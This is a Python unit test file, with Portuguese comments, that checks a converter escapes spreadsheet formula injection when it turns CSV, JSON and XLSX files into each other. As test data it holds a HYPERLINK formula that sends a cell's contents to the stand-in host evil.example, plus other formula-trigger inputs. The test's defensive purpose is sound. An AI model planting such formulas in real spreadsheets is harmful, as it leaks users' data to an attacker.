"""
SEC-03 — Dados de terceiros nunca viram fórmula ativa nas planilhas geradas.
"""
import csv
import json
import os
import sys
import tempfile
import unittest

sys.path.insert(0, os.path.abspath(os.path.join(os.path.dirname(__file__), "..")))

import openpyxl  # noqa: E402

from core import converter  # noqa: E402

TMP = tempfile.mkdtemp(prefix="prisma_sec03_")
PERIGOSO = '=HYPERLINK("http://evil.example/?x="&A1,"clique")'


def _csv_malicioso():
    p = os.path.join(TMP, "in.csv")
    with open(p, "w", newline="", encoding="utf-8") as f:
        w = csv.writer(f)
        w.writerow(["a", "b"])
        w.writerow([PERIGOSO, "-5"])
        w.writerow(["@SUM(1+1)", "+3"])
    return p


class TestFormulaInjection(unittest.TestCase):
    def _assert_texto(self, xlsx, celula, esperado):
        c = openpyxl.load_workbook(xlsx).active[celula]
        self.assertEqual(c.data_type, "s", f"{celula} virou {c.data_type}")
        self.assertEqual(c.value, esperado)

    def test_csv_para_xlsx(self):
        saida = os.path.join(TMP, "o.xlsx")
        converter.csv_para_xlsx(_csv_malicioso(), saida)
        self._assert_texto(saida, "A2", PERIGOSO)       # mesmo texto, mas como texto
        self._assert_texto(saida, "A3", "@SUM(1+1)")

    def test_json_para_xlsx(self):
        ent = os.path.join(TMP, "in.json")
        json.dump([{"nome": PERIGOSO, "v": 1}], open(ent, "w", encoding="utf-8"))
        saida = os.path.join(TMP, "j.xlsx")
        converter.json_para_xlsx(ent, saida)
        self._assert_texto(saida, "A2", PERIGOSO)

    def test_mesclar_planilhas(self):
        saida = os.path.join(TMP, "m.xlsx")
        converter.mesclar_planilhas([_csv_malicioso(), _csv_malicioso()], saida, "xlsx")
        self._assert_texto(saida, "A2", PERIGOSO)
        self._assert_texto(saida, "A4", PERIGOSO)

    def test_xlsx_preparado_para_pdf_continua_texto(self):
        # csv/json -> pdf passa por um XLSX temporário reaberto pelo openpyxl
        saida = os.path.join(TMP, "p.xlsx")
        converter.csv_para_xlsx(_csv_malicioso(), saida)
        converter._preparar_xlsx_para_pdf(saida)
        self._assert_texto(saida, "A2", PERIGOSO)

    def test_saida_csv_neutralizada(self):
        ent = os.path.join(TMP, "x.xlsx")
        converter.csv_para_xlsx(_csv_malicioso(), ent)
        saida = os.path.join(TMP, "x.csv")
        converter.xlsx_para_csv(ent, saida)
        linhas = list(csv.reader(open(saida, encoding="utf-8-sig")))
        self.assertEqual(linhas[1][0], "'" + PERIGOSO)
        self.assertEqual(linhas[2][0], "'@SUM(1+1)")

    def test_numeros_negativos_nao_mudam(self):
        self.assertEqual(converter._neutralizar_celula("-5"), "-5")
        self.assertEqual(converter._neutralizar_celula("+3,5"), "+3,5")
        self.assertEqual(converter._neutralizar_celula("-1e3"), "-1e3")
        self.assertEqual(converter._neutralizar_celula(-5), -5)
        self.assertEqual(converter._neutralizar_celula("-x"), "'-x")
        self.assertEqual(converter._neutralizar_celula("\t=1"), "'\t=1")


if __name__ == "__main__":
    unittest.main()
